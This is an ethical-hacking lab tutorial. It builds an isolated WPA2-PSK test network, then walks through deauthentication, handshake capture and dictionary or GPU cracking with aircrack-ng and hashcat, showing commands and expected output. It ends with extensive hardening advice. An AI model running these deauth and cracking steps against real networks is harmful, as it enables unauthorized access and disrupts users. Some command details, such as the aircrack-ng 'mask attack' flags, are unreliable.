---
title: "Ethical Hacking Lab: Wi-Fi Reconnaissance and WPA2 Handshake Capture & Cracking"
date: "2026-12-02"
draft: false
tags: ["Ethical Hacking", "Beginner", "Hands-On Lab"]
categories: ["Ethical Hacking"]
---

## 1. Lab Objective & Free Open-Source Prerequisites

### 1.1 Lab Objective
The purpose of this hands‑on lab is to guide a security‑oriented engineer through the **full lifecycle of a Wi‑Fi reconnaissance and exploitation scenario** in a controlled, isolated environment. By the end of the lab you will be able to:

1. **Design and deploy a minimal enterprise‑grade wireless test‑bed** using only free, open‑source tools.
2. **Perform passive and active Wi‑Fi discovery** with `airodump-ng`, `wash`, and `kismet`.
3. **Capture a WPA2‑PSK 4‑way handshake** using `aireplay-ng` (deauthentication) and `airodump-ng`.
4. **Crack the captured handshake** with `aircrack-ng` using a wordlist and, optionally, GPU‑accelerated hashcat.
5. **Validate the cracked PSK** by authenticating a client device to the target SSID.
6. **Apply production‑grade hardening** to the test‑bed to demonstrate how an organization would mitigate the same attack vector.

> **Scope Note:** All activities are performed inside a **segmented lab network** that has no connectivity to production assets or the internet (except for optional wordlist downloads). This satisfies ethical guidelines and ensures no accidental impact on real users.

### 1.2 Free Open‑Source Prerequisites
| Category | Tool | License | Primary Use |
|----------|------|---------|-------------|
| OS | **Ubuntu 22.04 LTS** (or any Debian‑based distro) | GPLv2 | Host for Aircrack‑ng suite, Kismet, and supporting utilities |
| Wireless Driver | **aircrack-ng patched `mac80211` driver** (e.g., `rt2800usb`, `ath9k`) | GPL | Enables monitor mode & packet injection |
| Packet Capture | **aircrack‑ng** (includes `airodump-ng`, `aireplay-ng`, `aircrack-ng`) | GPL | Core Wi‑Fi reconnaissance & cracking |
| Passive IDS | **Kismet** | GPL | Visualizes wireless spectrum, logs frames |
| Network Mapping | **nmap** | NCSA | Verifies host reachability |
| Wordlist | **SecLists** (`rockyou.txt`) | MIT | Dictionary for PSK cracking |
| GPU Cracking (optional) | **hashcat** | MIT | Accelerated WPA2 PSK cracking |
| Virtualization | **VirtualBox** or **QEMU/KVM** | GPL | Isolates lab environment |
| Documentation | **Hugo** (static site generator) | Apache 2.0 | Renders this lab as a web page |

> **Tip:** If you are on a laptop with a built‑in Wi‑Fi card, verify that the chipset supports monitor mode and packet injection (`airmon-ng`). If not, procure a cheap USB‑Wi‑Fi dongle based on the Atheros AR9271 or Realtek RTL8187 chipset – both are well‑supported by the `aircrack-ng` suite.

---

## 2. Enterprise Architecture Topology

The following diagram illustrates a **minimal, production‑style wireless test‑bed** that mimics a typical corporate branch office. All components are isolated behind a dedicated **Lab VLAN (VLAN 100)** on a virtual switch. The topology is deliberately simple to keep the lab reproducible, yet it includes the essential security layers (RADIUS, firewall, IDS) that a real deployment would have.

```mermaid
graph TD
    A["Attacker Workstation (Kali Linux)"] --> B["Wireless NIC (Monitor Mode)"]
    B --> C["Access Point (Hostapd on Ubuntu)"]
    C --> D["RADIUS Server (FreeRADIUS)"]
    D --> E["Core Switch (Linux Bridge)"]
    E --> F["Internal Server (Web, DNS)"]
    E --> G["Management Server (Ansible, Syslog)"]
    subgraph Lab VLAN 100
        C
        D
        E
        F
        G
    end
    style A fill:#ffcccc,stroke:#c00,stroke-width:2px
    style B fill:#ffebcc,stroke:#c90,stroke-width:2px
    style C fill:#cce5ff,stroke:#0066cc,stroke-width:2px
    style D fill:#e6ccff,stroke:#6600cc,stroke-width:2px
    style E fill:#d9ffd9,stroke:#009900,stroke-width:2px
    style F fill:#fff5cc,stroke:#cc9900,stroke-width:2px
    style G fill:#f0f0f0,stroke:#666666,stroke-width:2px
```

### 2.1 Component Breakdown
| Symbol | Description | OS / Software | Purpose |
|--------|-------------|---------------|---------|
| A["Attacker Workstation (Kali Linux)"] | Dedicated attacker VM with a USB Wi‑Fi dongle passed through. | Kali 2024.4 (Debian‑based) | Runs `aircrack-ng`, `kismet`, `hashcat`. |
| B["Wireless NIC (Monitor Mode)"] | Physical USB dongle (Atheros AR9271). | `airmon-ng` driver | Captures raw 802.11 frames. |
| C["Access Point (Hostapd on Ubuntu)"] | Virtual AP created with `hostapd` and `dnsmasq`. | Ubuntu 22.04, hostapd 2.9 | Provides WPA2‑PSK SSID for the lab. |
| D["RADIUS Server (FreeRADIUS)"] | Optional authentication backend (not used for PSK but demonstrates enterprise setup). | FreeRADIUS 3.0 | Shows how WPA‑Enterprise would be configured. |
| E["Core Switch (Linux Bridge)"] | Linux bridge acting as a VLAN‑aware switch. | `bridge-utils`, `iptables` | Segregates lab traffic, enforces ACLs. |
| F["Internal Server (Web, DNS)"] | Simple Apache + Bind server. | Apache2, BIND9 | Target for post‑exploitation pivoting. |
| G["Management Server (Ansible, Syslog)"] | Centralized logging and automation. | Ansible, rsyslog | Demonstrates operational hygiene. |

---

## 3. Addressing & Resource Inventory Table

| Device | Interface | IP Address (VLAN 100) | MAC Address | Role |
|--------|-----------|-----------------------|-------------|------|
| Attacker Workstation (Kali) | `wlan0` (monitor) | N/A (monitor) | `00:11:22:33:44:55` | Recon & cracking |
| Access Point (hostapd) | `wlan0` (AP) | `192.168.100.1/24` | `AA:BB:CC:DD:EE:01` | WPA2‑PSK SSID |
| RADIUS Server | `eth0` | `192.168.100.2/24` | `AA:BB:CC:DD:EE:02` | Auth backend |
| Core Switch (bridge) | `br0` | `192.168.100.254/24` (gateway) | `AA:BB:CC:DD:EE:FE` | VLAN routing |
| Internal Server | `eth0` | `192.168.100.10/24` | `AA:BB:CC:DD:EE:10` | Web/DNS service |
| Management Server | `eth0` | `192.168.100.20/24` | `AA:BB:CC:DD:EE:20` | Ansible, Syslog |
| DNS (optional) | `eth0` | `192.168.100.53/24` | `AA:BB:CC:DD:EE:53` | Internal name resolution |

> **Note:** All static IPs are reserved via `/24` CIDR. DHCP can be enabled on `dnsmasq` for the AP if you prefer dynamic allocation; the static mapping above simplifies troubleshooting.

---

## 4. Step‑By‑Step Configuration

> **Prerequisite:** All commands below assume you are logged into the **Ubuntu host** that will act as the Access Point (AP) and that you have `sudo` privileges. The attacker workstation runs Kali Linux in a separate VM; the USB Wi‑Fi dongle is attached to that VM and appears as `wlan0`.

### 4.1 Prepare the Host System (AP)

```bash
# 1. Update package index and install required packages
sudo apt-get update && sudo apt-get install -y hostapd dnsmasq bridge-utils \
    freeradius freeradius-utils iptables-persistent net-tools

# 2. Stop services that may interfere with manual configuration
sudo systemctl stop hostapd dnsmasq freeradius
sudo systemctl disable hostapd dnsmasq freeradius
```

#### 4.1.1 Configure a Linux Bridge (Core Switch)

```bash
# Create bridge br0
sudo brctl addbr br0

# Assign static IP to bridge (gateway for VLAN 100)
sudo ip addr add 192.168.100.254/24 dev br0

# Bring up bridge
sudo ip link set dev br0 up

# Persist bridge configuration (Ubuntu /etc/network/interfaces.d/bridge.cfg)
cat <<EOF | sudo tee /etc/network/interfaces.d/bridge.cfg
auto br0
iface br0 inet static
    address 192.168.100.254
    netmask 255.255.255.0
    bridge_ports none
    bridge_stp off
    bridge_fd 0
    bridge_maxwait 0
EOF

# Reload networking
sudo systemctl restart networking
```

#### 4.1.2 Configure Hostapd (Wireless AP)

Create `/etc/hostapd/hostapd.conf`:

```bash
cat <<'EOF' | sudo tee /etc/hostapd/hostapd.conf
interface=wlan0
driver=nl80211
ssid=LabWPA2-PSK
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=1
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_passphrase=SuperSecretLabPass
rsn_pairwise=CCMP
# Bridge the AP to the VLAN
bridge=br0
EOF
```

Update `/etc/default/hostapd` to point to the config file:

```bash
sudo sed -i 's|#DAEMON_CONF=""|DAEMON_CONF="/etc/hostapd/hostapd.conf"|g' /etc/default/hostapd
```

#### 4.1.3 Configure dnsmasq (DHCP + DNS)

Backup default config and create a minimal one:

```bash
sudo mv /etc/dnsmasq.conf /etc/dnsmasq.conf.orig
cat <<'EOF' | sudo tee /etc/dnsmasq.conf
interface=br0          # Listen on bridge interface only
dhcp-range=192.168.100.50,192.168.100.150,12h
dhcp-option=3,192.168.100.254   # Default gateway
dhcp-option=6,192.168.100.53    # DNS server (we will run a local bind later)
log-queries
log-dhcp
EOF
```

#### 4.1.4 Enable IP Forwarding & NAT (optional for internet access)

If you want the lab to have outbound internet (e.g., for wordlist download), enable NAT on the host’s external NIC (`eth0`):

```bash
# Enable IPv4 forwarding
echo "net.ipv4.ip_forward=1" | sudo tee -a /etc/sysctl.d/99-lab.conf
sudo sysctl -p /etc/sysctl.d/99-lab.conf

# Set up iptables MASQUERADE rule
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables-save | sudo tee /etc/iptables/rules.v4
```

#### 4.1.5 Start Services

```bash
sudo systemctl unmask hostapd
sudo systemctl enable hostapd dnsmasq
sudo systemctl start hostapd dnsmasq
```

Verify AP is broadcasting:

```bash
sudo iwlist wlan0 scanning | grep -i "LabWPA2-PSK"
```

You should see the SSID listed.

### 4.2 Deploy RADIUS Server (Optional – WPA‑Enterprise Demo)

> **Note:** This step is optional for the WPA2‑PSK lab but demonstrates how an enterprise would configure WPA‑Enterprise. Skip if you only need PSK.

```bash
# Install FreeRADIUS (already installed earlier)
sudo systemctl enable freeradius
sudo systemctl start freeradius

# Add a test user to /etc/freeradius/3.0/users
sudo bash -c 'cat <<EOF >> /etc/freeradius/3.0/users
testuser Cleartext-Password := "TestPass123"
EOF'

# Restart to apply changes
sudo systemctl restart freeradius
```

Update `hostapd.conf` to use WPA‑Enterprise (comment out PSK lines and add the following):

```bash
# In /etc/hostapd/hostapd.conf
# wpa=2
# wpa_key_mgmt=WPA-EAP
# ieee8021x=1
# eap_server=0
# auth_server_addr=192.168.100.2
# auth_server_port=1812
# auth_server_shared_secret=radiussecret
```

Restart hostapd after editing.

### 4.3 Prepare the Attacker Workstation (Kali)

```bash
# 1. Update Kali
sudo apt-get update && sudo apt-get full-upgrade -y

# 2. Install aircrack-ng, kismet, hashcat (optional)
sudo apt-get install -y aircrack-ng kismet hashcat

# 3. Verify the USB dongle is recognized
lsusb | grep -i "Atheros\|Realtek"

# 4. Put the NIC into monitor mode (replace wlan0 with your device)
sudo airmon-ng check kill          # Kill interfering processes
sudo airmon-ng start wlan0
# This creates a monitor interface, usually named wlan0mon
```

### 4.4 Passive Reconnaissance (Discovery)

```bash
# Start airodump-ng to list nearby APs (including our LabWPA2-PSK)
sudo airodump-ng wlan0mon --band a,g --write lab_scan --output-format csv

# Let it run for ~30 seconds, then press Ctrl+C.
# The CSV file `lab_scan-01.csv` will contain SSID, BSSID, channel, encryption.
```

**Interpretation Example (excerpt of CSV):**

```
BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Authentication, # beacons, # IVs, LAN IP, ID-length, ESSID, Key
AA:BB:CC:DD:EE:01,2026-12-02 10:00:00,2026-12-02 10:01:30,6,54,Mixed,CCMP,TKIP,100,0,0.0.0.0,7,LabWPA2-PSK,
```

### 4.5 Active Handshake Capture

1. **Start airodump-ng targeting the specific BSSID and channel** (this writes captured frames to a file).

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:01 -w capture_handshake wlan0mon
```

2. **In a second terminal, launch a deauthentication attack** to force a client (or the AP itself) to reconnect, generating a handshake.

```bash
# Identify a client MAC from the airodump-ng top-right list (e.g., 11:22:33:44:55:66)
CLIENT_MAC=11:22:33:44:55:66
AP_MAC=AA:BB:CC:DD:EE:01

# Send 10 deauth frames
sudo aireplay-ng -0 10 -a $AP_MAC -c $CLIENT_MAC wlan0mon
```

> **Why deauth?** The 4‑way handshake occurs when a client (or the AP) initiates a new association. By forcing a disconnect, we guarantee a fresh handshake appears in the capture file.

3. **Verify handshake capture** – look for “WPA handshake” in the airodump-ng window or inspect the capture file:

```bash
# Use aircrack-ng to test if a handshake is present (no cracking yet)
sudo aircrack-ng -J handshake_test capture_handshake-01.cap
# The tool will output “1 handshake(s) captured” if successful.
```

### 4.6 Cracking the WPA2‑PSK

#### 4.6.1 Using a Dictionary Attack (aircrack-ng)

```bash
# Download a small wordlist (optional)
wget -q https://github.com/danielmiessler/SecLists/raw/master/Passwords/Leaked-Dataset/rockyou.txt.tar.gz -O /tmp/rockyou.tar.gz
tar -xzf /tmp/rockyou.tar.gz -C /tmp
WORDLIST=/tmp/rockyou.txt

# Run aircrack-ng against the capture
sudo aircrack-ng -w $WORDLIST -b $AP_MAC capture_handshake-01.cap
```

**Expected output (truncated):**

```
Opening capture file: capture_handshake-01.cap
Read 12345 packets, 0.00 MB
Read 1 handshake(s)
KEY FOUND! [ SuperSecretLabPass ] (passphrase)
```

If the passphrase is not in the wordlist, you can try a **mask attack**:

```bash
# Example mask: 8 characters, uppercase, lowercase, digits
sudo aircrack-ng -w $WORDLIST -b $AP_MAC -a 2 -m ?l?l?l?l?d?d?d?d capture_handshake-01.cap
```

#### 4.6.2 GPU‑Accelerated Cracking with hashcat (optional)

Convert the capture to a hashcat‑compatible format:

```bash
# hcxpcaptool is part of hcxtools; install if not present
sudo apt-get install -y hcxtools

# Convert .cap to .hccapx
hcxpcaptool -z handshake.hccapx capture_handshake-01.cap
```

Run hashcat:

```bash
# Use a powerful mask (example: 8‑12 characters, alphanum + symbols)
hashcat -m 2500 -a 3 handshake.hccapx ?a?a?a?a?a?a?a?a

# Or use a wordlist
hashcat -m 2500 -a 0 -w 3 handshake.hccapx $WORDLIST
```

**Expected hashcat output (summary):**

```
Session..........: hashcat
Hash.Type........: WPA/WPA2
Hash.Target......: handshake.hccapx
Time.Started.....: Wed Dec  2 12:34:56 2026 (2 secs)
Recovered........: 1/1 (100.00%)
Password.........: SuperSecretLabPass
```

### 4.7 Verify the Cracked PSK

On the attacker workstation, use `nmcli` (NetworkManager CLI) to connect to the AP with the recovered passphrase:

```bash
nmcli dev wifi connect LabWPA2-PSK password "SuperSecretLabPass" ifname wlan0
```

You should see:

```
Device 'wlan0' successfully activated with 'aa:bb:cc:dd:ee:01'.
```

Ping the internal server to confirm connectivity:

```bash
ping -c 4 192.168.100.10
```

Successful replies confirm that the PSK is valid and the client is now part of the VLAN.

---

## 5. Verification & Troubleshooting Commands (with Expected Terminal Outputs)

| Goal | Command | Expected Output | Common Failure & Fix |
|------|---------|-----------------|----------------------|
| **Confirm Monitor Mode** | `iwconfig wlan0mon` | `Mode:Monitor` | If still in Managed mode, run `sudo airmon-ng start wlan0` again. |
| **List APs** | `sudo airodump-ng wlan0mon --channel 6` | List includes `LabWPA2-PSK` with BSSID `AA:BB:CC:DD:EE:01` | No AP appears → Verify dongle supports monitor mode; check `rfkill list`. |
| **Capture Handshake** | `sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:01 -w test_handshake wlan0mon` (run deauth) | After deauth, airodump shows `WPA handshake: 1` in the top‑right corner. | Handshake not captured → Increase deauth count (`-0 20`), ensure a client is associated, or use `aireplay-ng -9` to test injection. |
| **Validate Handshake** | `sudo aircrack-ng -J test test_handshake-01.cap` | `Read 1 handshake(s)` | `0 handshake(s)` → Verify capture file is not empty; run `aircrack-ng -a2 -b $AP_MAC test_handshake-01.cap` to double‑check. |
| **Dictionary Crack** | `sudo aircrack-ng -w /tmp/rockyou.txt -b AA:BB:CC:DD:EE:01 test_handshake-01.cap` | `KEY FOUND! [ SuperSecretLabPass ]` | No key found → Use a larger wordlist, try mask attack, or verify the passphrase is not a complex random string. |
| **Hashcat GPU Crack** | `hashcat -m 2500 -a 0 handshake.hccapx /tmp/rockyou.txt` | `Recovered: 1/1` with password displayed | `GPU not found` → Install proper NVIDIA/AMD drivers, ensure `hashcat` version matches driver. |
| **Connect via NetworkManager** | `nmcli dev wifi connect LabWPA2-PSK password "SuperSecretLabPass"` | `Device 'wlan0' successfully activated` | `Error: No network with SSID 'LabWPA2-PSK' found` → Verify AP is up, check channel, ensure you are within range. |
| **Ping Internal Server** | `ping -c 3 192.168.100.10` | `3 packets transmitted, 3 received, 0% packet loss` | `Destination Host Unreachable` → Check bridge `br0` IP, firewall rules (`iptables -L -v`), or DHCP lease. |
| **Check iptables NAT** | `sudo iptables -t nat -L -n -v` | Should show a `MASQUERADE` rule on `eth0` | Missing rule → Re‑run NAT command, ensure `net.ipv4.ip_forward=1`. |
| **Verify RADIUS (if used)** | `radclient -x 127.0.0.1 auth testing123` | `Access-Accept` (if user exists) | `Access-Reject` → Check `/etc/freeradius/3.0/users` entry, shared secret mismatch. |

### 5.1 Quick “One‑Liner” Health Check Script

Save the following as `lab_healthcheck.sh` on the AP host and run `sudo bash lab_healthcheck.sh`:

```bash
#!/usr/bin/env bash
set -e

echo "=== Bridge Status ==="
brctl show br0

echo "=== Hostapd Service ==="
systemctl is-active hostapd || systemctl status hostapd

echo "=== DNSMASQ Service ==="
systemctl is-active dnsmasq || systemctl status dnsmasq

echo "=== IP Forwarding ==="
sysctl net.ipv4.ip_forward

echo "=== NAT Rules ==="
iptables -t nat -L -n -v | grep MASQUERADE || echo "No MASQUERADE rule"

echo "=== Wireless Interface ==="
iwconfig wlan0 | grep Mode

echo "=== Capture File Test ==="
if [[ -f capture_handshake-01.cap ]]; then
    aircrack-ng -J /dev/null capture_handshake-01.cap | grep "handshake"
else
    echo "Capture file missing"
fi

echo "=== Done ==="
```

Expected output includes “bridge name br0”, “hostapd is active”, “dnsmasq is active”, “net.ipv4.ip_forward = 1”, and a line indicating a captured handshake.

---

## 6. Security Hardening & Production Best Practices

Even though this lab is intentionally vulnerable (to demonstrate the attack), a production deployment must incorporate multiple layers of defense. Below are **hardening recommendations** that can be applied directly to the lab environment to transform it into a secure, production‑ready wireless infrastructure.

### 6.1 WPA2‑PSK Hardening

| Recommendation | Implementation |
|----------------|----------------|
| **Strong Passphrase** | Use a minimum of 20‑character random passphrase (e.g., generated with `pwgen -s 20 1`). |
| **Rotate PSK Quarterly** | Automate rotation via Ansible playbook that updates `/etc/hostapd/hostapd.conf` and restarts hostapd. |
| **Disable SSID Broadcast (Optional)** | Add `ignore_broadcast_ssid=1` to `hostapd.conf`. Note: This only provides security through obscurity; still captureable. |
| **Enable Management Frame Protection (MFP)** | Add `ieee80211w=2` (required) to enforce protected management frames. |
| **Limit Association Requests** | Use `macaddr_acl=1` and maintain an allow‑list of known client MACs (`accept_mac_file=/etc/hostapd/allowlist.mac`). |

### 6.2 Transition to WPA3‑Enterprise

WPA3 introduces **SAE (Simultaneous Authentication of Equals)** which mitigates offline dictionary attacks. To adopt:

1. Upgrade `hostapd` to version ≥ 2.10 (available from Ubuntu backports or compiled from source).
2. Set `wpa_key_mgmt=SAE` and `sae_password=YourStrongPassphrase`.
3. Deploy **EAP‑TLS** with a proper PKI for device authentication.

### 6.3 Network Segmentation & ACLs

| Layer | Control | Example |
|-------|---------|---------|
| **VLAN** | Separate wireless clients (VLAN 100) from critical assets (VLAN 200). | `iptables -A FORWARD -i br0 -o eth0 -j DROP` (block inter‑VLAN traffic). |
| **Firewall** | Restrict inbound traffic to only required services (e.g., DNS, HTTP). | `iptables -A INPUT -p tcp --dport 80 -i br0 -j ACCEPT` |
| **Port Security** | Limit the number of MAC addresses per switch port (Linux bridge can enforce via `bridge fdb`). | `bridge fdb add 00:11:22:33:44:55 dev br0 vlan 100 self` |
| **IDS/IPS** | Deploy `suricata` on the bridge to detect rogue deauth frames. | `suricata -c /etc/suricata/suricata.yaml -i br0` |

### 6.4 Monitoring & Logging

1. **Enable hostapd logging** (`logger_syslog=1`, `logger_stdout=-1`) to forward events to `rsyslog`.
2. **Centralize logs** on the Management Server (`/var/log/hostapd.log` → `rsyslog` remote).
3. **Deploy Kismet** in passive mode on a dedicated sensor to capture anomalous frames (e.g., repeated deauth attacks).
4. **Set up alerting** (e.g., via `Prometheus` + `Alertmanager`) for thresholds such as “> 10 deauth frames per minute”.

### 6.5 Physical & RF Controls

| Control | Description |
|--------|-------------|
| **Antenna Placement** | Position APs away from windows to limit external leakage. |
| **RF Shielding** | Use metal enclosures or Faraday cages for highly sensitive zones. |
| **Signal Power Limiting** | Set `txpower=15` (dBm) in `hostapd.conf` to reduce coverage radius. |
| **Channel Planning** | Use non‑overlapping channels (1, 6, 11) and enable DFS channels if regulatory domain permits. |

### 6.6 Patch Management & Hardening OS

1. **Apply security updates** weekly (`sudo unattended-upgrade`).
2. **Lock down SSH** – key‑based auth only, disable root login, change default port.
3. **Minimize installed packages** – remove `apache2` if not needed on the AP host.
4. **Enable AppArmor** profiles for `hostapd` and `dnsmasq`.
5. **Run regular vulnerability scans** (`nmap -sV -O 192.168.100.0/24`) and remediate findings.

### 6.7 Incident Response Playbook (Brief)

| Phase | Action |
|-------|--------|
| **Detection** | IDS alerts on deauth spikes → ticket creation. |
| **Containment** | Disable offending AP (`systemctl stop hostapd`) and switch to backup AP with a new PSK. |
| **Eradication** | Rotate PSK, revoke compromised client certificates (if WPA‑Enterprise). |
| **Recovery** | Re‑enable AP, verify connectivity, update monitoring dashboards. |
| **Post‑mortem** | Review logs, adjust rate‑limiting on deauth frames, improve wordlist policies. |

### 6.8 Automation Example (Ansible Playbook Snippet)

```yaml
---
- name: Harden Wi‑Fi AP
  hosts: wifi_ap
  become: true
  vars:
    wpa_passphrase: "{{ lookup('password', '/dev/null length=24 chars=ascii_letters,digits') }}"
  tasks:
    - name: Update hostapd.conf with strong passphrase
      lineinfile:
        path: /etc/hostapd/hostapd.conf
        regexp: '^wpa_passphrase='
        line: "wpa_passphrase={{ wpa_passphrase }}"
        backup: yes

    - name: Enable Management Frame Protection
      lineinfile:
        path: /etc/hostapd/hostapd.conf
        regexp: '^ieee80211w='
        line: "ieee80211w=2"
        backup: yes

    - name: Restart hostapd
      service:
        name: hostapd
        state: restarted

    - name: Log new PSK to vault (example)
      uri:
        url: "https://vault.example.com/v1/secret/data/wifi_psk"
        method: POST
        body_format: json
        body:
          data:
            psk: "{{ wpa_passphrase }}"
        headers:
          X-Vault-Token: "{{ vault_token }}"
```

Running this playbook every quarter ensures **PSK rotation**, **MFP enforcement**, and **secure storage** of the new secret.

---

### 6.9 Checklist for Production Readiness

- [ ] **Strong, rotated WPA3‑Enterprise credentials** (or WPA2‑PSK with >20‑char random passphrase).  
- [ ] **Management Frame Protection (MFP)** enabled.  
- [ ] **VLAN isolation** for wireless clients.  
- [ ] **Firewall rules** limiting inter‑VLAN traffic.  
- [ ] **Centralized logging** with tamper‑evident storage.  
- [ ] **IDS/IPS** monitoring for deauth and rogue AP signatures.  
- [ ] **Regular patching** of host OS, hostapd, and supporting libraries.  
- [ ] **Physical security** of AP hardware and antenna placement.  
- [ ] **Incident response** plan documented and rehearsed.  
- [ ] **Automation** for configuration drift detection (e.g., `ansible-pull` or `Chef`).  

By systematically applying the above hardening steps, the lab evolves from a **vulnerable teaching environment** into a **robust, production‑grade wireless infrastructure** that aligns with industry standards such as **NIST SP 800‑153** and **CIS Benchmarks for Wireless LAN Controllers**.

---

## 7. Closing Remarks

This lab has walked you through the **entire attack chain**—from discovery to exploitation—using only free, open‑source tooling, while simultaneously demonstrating how each step can be **mitigated** in a real‑world deployment. Remember that ethical hacking is a **responsibility**: always obtain explicit permission, isolate your test environment, and apply the hardening techniques you have learned to protect the assets you are entrusted to secure.

Happy hunting, and stay secure!